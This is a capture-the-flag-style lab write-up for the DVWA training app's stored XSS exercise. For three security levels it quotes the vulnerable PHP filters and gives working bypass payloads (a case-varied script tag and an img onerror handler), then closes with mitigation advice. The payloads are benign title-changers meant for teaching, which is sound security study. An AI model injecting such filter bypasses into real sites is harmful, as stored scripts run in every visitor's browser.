# DVWA - Stored XSS

## Description

**Vulnerability:** Stored (Persistent) Cross-Site Scripting
**Impact:** A payload saved in the guestbook database executes in the browser of **every** user who later views the page — no crafted link required. This is the most dangerous XSS class.

Full vulnerable source for each level is in [`./source/`](./source/).

In these screenshots the payload runs `document.title='STORED-XSS-FIRED'` so the changed tab title proves persistent execution. (The on-screen form caps field length with `maxlength`; that is a client-side control only and is removed trivially by editing the DOM or sending the POST directly.)

---

## LOW Security Level

The `name` and `message` fields are only escaped for SQL, not for HTML output ([`source/low.php`](./source/low.php)):

```php
$message = mysqli_real_escape_string($..., stripslashes( trim( $_POST['mtxMessage'] ) ));
$name    = mysqli_real_escape_string($..., trim( $_POST['txtName'] ));
// stored, then echoed back into the page unencoded
```

Payload (in the message box):

```
<script>document.title='STORED-XSS-FIRED'</script>
```

Result (tab title changes on load, payload persisted):

![Stored script fires at low level](./screenshots/low.png)

---

## MEDIUM Security Level

The **message** is now hardened (`strip_tags` + `htmlspecialchars`), but the **name** field only strips the literal lowercase `<script>` ([`source/medium.php`](./source/medium.php)):

```php
$name = str_replace( '<script>', '', $name );   // name: weak blacklist
```

So we inject through the `name` field with a case variation (the `maxlength` on the name input is stripped client-side first):

```
<sCRipT>document.title='STORED-XSS-FIRED'</sCRipT>
```

Result:

![Name-field case-variation bypass at medium level](./screenshots/medium.png)

---

## HIGH Security Level

The name field uses the same `script`-only regex seen in reflected XSS high ([`source/high.php`](./source/high.php)):

```php
$name = preg_replace( '/<(.*)s(.*)c(.*)r(.*)i(.*)p(.*)t/i', '', $name );
```

Again, avoid the `script` tag and use an event handler:

```
<img src=x onerror=document.title='STORED-XSS-FIRED'>
```

Result:

![img onerror stored payload at high level](./screenshots/high.png)

---

## Mitigation

- Encode on output for the correct context (`htmlspecialchars`) **everywhere** the stored value is rendered — apply it to *all* fields, not just one.
- Validate/encode on input as defence-in-depth and deploy a strict CSP.
- Treat every stored field as attacker-controlled; the medium level shows how one unguarded field is enough.

## Resources

- https://owasp.org/www-community/attacks/xss/
- https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
- https://portswigger.net/web-security/cross-site-scripting/stored
